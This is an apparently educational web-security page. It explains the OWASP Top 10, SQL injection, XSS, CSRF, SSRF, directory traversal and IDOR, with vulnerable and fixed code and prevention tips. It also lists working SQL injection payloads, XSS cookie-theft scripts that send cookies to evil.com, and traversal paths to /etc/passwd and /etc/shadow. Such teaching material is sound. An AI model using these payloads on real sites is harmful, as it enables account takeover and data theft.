---
title: Web vulnerabilities
description: OWASP Top 10, SQL injection, XSS, CSRF, SSRF — understanding and preventing the main web application vulnerabilities.
---

## OWASP Top 10 {#owasp}

The **OWASP Top 10** is a ranking of the most critical web vulnerabilities, regularly updated by the Open Web Application Security Project.

| #   | Category (2021)                            | Description                                  |
| --- | ------------------------------------------ | -------------------------------------------- |
| 1   | Broken Access Control                      | Access to unauthorized resources             |
| 2   | Cryptographic Failures                     | Weak or missing encryption                   |
| 3   | Injection                                  | SQL, NoSQL, OS, LDAP injection               |
| 4   | Insecure Design                            | Architectural design flaws                   |
| 5   | Security Misconfiguration                  | Default configuration, open ports            |
| 6   | Vulnerable and Outdated Components         | Libraries with known CVEs                    |
| 7   | Identification and Authentication Failures | Weak authentication, poorly managed sessions |
| 8   | Software and Data Integrity Failures       | Unverified updates, unsecured CI/CD          |
| 9   | Security Logging and Monitoring Failures   | No logs, detection impossible                |
| 10  | Server-Side Request Forgery (SSRF)         | The server performs arbitrary requests       |

## SQL injection {#sqli}

SQL injection occurs when user data is inserted directly into a SQL query without validation or escaping.

### How it works

```
Normal query:
SELECT * FROM users WHERE username = 'admin' AND password = 'secret'

Injection:
SELECT * FROM users WHERE username = '' OR 1=1--' AND password = ''
                                         ^^^^^^^^
                        The condition is always true  →  access granted
```

The `--` comments out the rest of the query, making the password check irrelevant.

### Types of SQL injection

| Type                | Principle                                  | Detection                                      |
| ------------------- | ------------------------------------------ | ---------------------------------------------- |
| **Union-based**     | Uses `UNION SELECT` to extract data        | Results visible on the page                    |
| **Error-based**     | Exploits SQL error messages                | SQL errors displayed                           |
| **Blind (boolean)** | Asks true/false questions via the response | Different responses depending on the condition |
| **Blind (time)**    | Uses `SLEEP()` to infer information        | Variable response time                         |
| **Out-of-band**     | Exfiltrates via DNS or HTTP                | Rare, requires special conditions              |

### Vulnerable vs fixed example

**Vulnerable PHP code:**

```php
// VULNERABLE: user input concatenated directly into SQL query
$query = "SELECT * FROM users WHERE username = '" . $_POST['username'] . "'
          AND password = '" . $_POST['password'] . "'";
$result = mysqli_query($conn, $query);
```

**Fixed PHP code:**

```php
// SECURE: parameterized query prevents SQL injection
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $_POST['username'], $_POST['password']);
$stmt->execute();
$result = $stmt->get_result();
```

### Common payloads

```sql
-- Login bypass
' OR 1=1--
' OR 'a'='a
admin'--

-- Extract database version
' UNION SELECT NULL,version()--

-- List tables
' UNION SELECT NULL,table_name FROM information_schema.tables--

-- Extract columns
' UNION SELECT NULL,column_name FROM information_schema.columns WHERE table_name='users'--

-- Extract data
' UNION SELECT username,password FROM users--
```

## Cross-Site Scripting (XSS) {#xss}

**XSS** allows injecting JavaScript code into a web page viewed by other users.

### Types of XSS

| Type          | Storage         | Trigger                       | Severity |
| ------------- | --------------- | ----------------------------- | -------- |
| **Reflected** | No (in the URL) | Clicking a malicious link     | Medium   |
| **Stored**    | Yes (in the DB) | Visiting the compromised page | High     |
| **DOM-based** | No              | Client-side DOM manipulation  | Medium   |

### Reflected XSS example

```
Malicious URL:
https://site.com/search?q=<script>document.location='https://evil.com/steal?c='+document.cookie</script>
```

### Common payloads

```html
<!-- Basic alert (proof of concept) -->
<script>
    alert("XSS");
</script>

<!-- Cookie theft -->
<script>
    document.location = "https://evil.com/steal?c=" + document.cookie;
</script>

<!-- Event handler (bypasses some filters) -->
<img src="x" onerror="alert('XSS')" />

<!-- SVG-based -->
<svg onload="alert('XSS')">
    <!-- Without script tags -->
    <body onload="alert('XSS')"></body>
</svg>
```

### Prevention

```javascript
// VULNERABLE: inserting user input directly into HTML
element.innerHTML = userInput;

// SECURE: use textContent instead (escapes HTML)
element.textContent = userInput;
```

**Protective measures:**

- **Escape** data before display (HTML entities: `<` → `&lt;`)
- **Content Security Policy (CSP)** — Restrict allowed script sources
- **HttpOnly** on cookies — Prevents access via JavaScript
- **Server-side validation** — Never trust client-side data

## Cross-Site Request Forgery (CSRF) {#csrf}

**CSRF** forces an authenticated user to perform an unwanted action on a site where they are logged in.

```
1. Victim logged in on bank.com (active session cookie)
2. Victim visits evil.com
3. evil.com contains:
   <img src="https://bank.com/transfer?to=attacker&amount=1000">
4. The browser sends the request with the session cookie → transfer executed
```

### Prevention

- **CSRF token** — A unique token per form, verified server-side
- **SameSite cookies** — Prevents cookies from being sent in cross-site requests
- **Referer/Origin check** — Reject requests coming from other domains

## Server-Side Request Forgery (SSRF) {#ssrf}

**SSRF** makes the server execute HTTP requests toward internal or external resources.

```
Normal request:
Client  →  Server  →  https://public-api.com/data

SSRF:
Client  →  Server  →  http://localhost:8080/admin    (access to internal network)
Client  →  Server  →  http://169.254.169.254/...     (AWS/GCP cloud metadata)
```

**Potential impact:**

- Access to internal services (databases, admin panels)
- Reading cloud metadata (AWS credentials, tokens)
- Internal port scanning
- Data exfiltration

## Other common vulnerabilities {#others}

### Broken authentication

- Sessions that never expire
- Predictable session IDs
- No protection against login brute force
- Passwords stored in plaintext (see [Passwords](/en/help/hacking/passwords))

### Directory traversal

Accessing files outside the web directory:

```
https://site.com/file?name=../../../../etc/passwd
https://site.com/download?path=../../../etc/shadow
```

### Insecure Direct Object Reference (IDOR)

Accessing other users' data by altering an identifier:

```
https://site.com/invoice?id=1001    (your invoice)
https://site.com/invoice?id=1002    (another user's invoice → IDOR)
```

## Summary {#summary}

| Vulnerability           | Impact                      | Prevention                             |
| ----------------------- | --------------------------- | -------------------------------------- |
| **SQL Injection**       | Full access to the database | Prepared statements, ORM               |
| **XSS**                 | Session theft, defacement   | Escaping, CSP, HttpOnly                |
| **CSRF**                | Unconsented actions         | CSRF tokens, SameSite cookies          |
| **SSRF**                | Access to internal network  | URL whitelist, blocking private ranges |
| **Directory traversal** | Reading system files        | Path validation, chroot                |
| **IDOR**                | Access to other users' data | Server-side access control             |

## Web tools {#tools}

| Tool                 | Usage                                 |
| -------------------- | ------------------------------------- |
| **Burp Suite**       | Interception proxy, scanner, repeater |
| **OWASP ZAP**        | Open source alternative to Burp Suite |
| **Browser DevTools** | Inspect requests, cookies, DOM        |
| **SQLMap**           | SQL injection automation              |
| **XSSStrike**        | XSS detection and exploitation        |
| **Nikto**            | Web vulnerability scanner             |

## Going further {#next}

- [Scanning and enumeration](/en/help/hacking/scanning) — discover exposed web services
- [Passwords](/en/help/hacking/passwords) — attacks on authentication
- [Toolbox](/en/help/hacking/tools) — Burp Suite, OWASP ZAP and other web tools
